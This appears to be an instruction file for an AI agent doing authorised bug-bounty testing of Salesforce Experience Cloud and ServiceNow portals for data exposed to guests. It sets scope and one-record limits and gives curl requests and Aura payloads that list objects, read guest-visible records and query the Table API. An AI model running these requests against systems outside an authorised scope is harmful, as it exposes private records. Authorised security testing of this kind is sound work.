---
name: saas-platforms
description: "Salesforce Experience Cloud and ServiceNow testing. Use when a portal runs on my.site.com, force.com, /s/ with Aura or Lightning, or service-now.com: records a guest can read, widget-simple-list, Table API, open self-registration."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Salesforce and ServiceNow portals

The platform is fine; the customer gave guests too many rights. So it is the customer's bug, for the customer's program. Is the
portal in scope, although it runs on somebody else's servers? If not, stop.

Read one record per table, and the count. No dump, no walking through ids. Nothing that writes.

Salesforce
1. Recognise: *.my.site.com, *.force.com, paths with /s/, also on the company's own domain. The endpoint is one of
   /s/sfsites/aura, /s/aura, /aura, /sfsites/aura:
   curl -s https://HOST/s/sfsites/aura -d '{}'     aura:invalidSession in the answer = found
2. From the HTML of /s/ take the values of "fwuid" and "app" (often siteforce:communityApp).
3. Write two files. ctx.json: {"mode":"PROD","fwuid":"FWUID","app":"APP","loaded":{},"dn":[],"globals":{},"uad":false}
   msg.json, which lists the objects:
   {"actions":[{"id":"1;a","descriptor":"aura://HostConfigController/ACTION$getConfigData","callingDescriptor":"UNKNOWN","params":{}}]}
   curl -s https://HOST/s/sfsites/aura --data-urlencode message@msg.json --data-urlencode aura.context@ctx.json -d aura.token=null
   The names are the keys of apiNamesToKeyPrefixes. Names with __c are the company's own. clientOutOfSync = wrong fwuid: the
   answer names the expected one.
4. Ask for one record of an object: in msg.json use
   {"actions":[{"id":"1;a","descriptor":"serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems","callingDescriptor":"UNKNOWN","params":{"entityNameOrId":"Case","layoutType":"COMPACT","pageSize":1,"currentPage":1,"useTimeout":false,"getCount":true,"enableRowActions":false}}]}
   Try User, Contact, Account, Case, Lead, ContentDocument and the __c names. totalCount and a record = a guest reads it.
   SUCCESS with an empty list = no rows for you: no bug.
5. Own Apex methods (apex:// in the scripts): an @AuraEnabled method in a class "without sharing" ignores the record rules:
   only methods that read, with your own ids (idor).
6. Can one register (/s/login/SelfRegister)? Repeat 3 to 5 with your own account: send its cookie and the aura.token from the page.
The user may also run google/aura-inspector outside: python3 aura_cli.py -u https://HOST

ServiceNow
1. Recognise: *.service-now.com, /login.do, /sp. Get a guest session and its token:
   curl -s -c jar https://HOST/login.do | grep -oE "g_ck = '[0-9a-z]+'"
2. The list widget, with that token:
   curl -s -b jar -H 'X-UserToken: TOKEN' -H 'Content-Type: application/json' -H 'Accept: application/json' -d '{}' 'https://HOST/api/now/sp/widget/widget-simple-list?t=incident&f=short_description'
   also t=kb_knowledge&f=text, t=cmn_department&f=name, t=sc_cat_item&f=name, t=sys_attachment&f=file_name
   - "count" above 0 and a filled display_value = private data open to guests.
   - count above 0 but empty values = the rows exist, the fields are protected: much weaker, say so.
3. The Table API has its own rules: curl -s -b jar -H 'X-UserToken: TOKEN' -H 'Accept: application/json'
   'https://HOST/api/now/table/incident?sysparm_limit=1&sysparm_fields=number'     401 or 403 = healthy
4. CVE-2024-4879 and CVE-2024-5217: code in templates without a login. Report by version; /stats.do often shows the build.

Proof
- The request as a guest, the count, one record with names and numbers blacked out, and why it isn't meant to be public.

Do not report
- Public articles, a catalogue for customers, /stats.do alone, an endpoint that answers, a count without rows as a "data leak".
Fix: guest profile and sharing rules to nothing, ACLs without role public, sign-up off or limited.
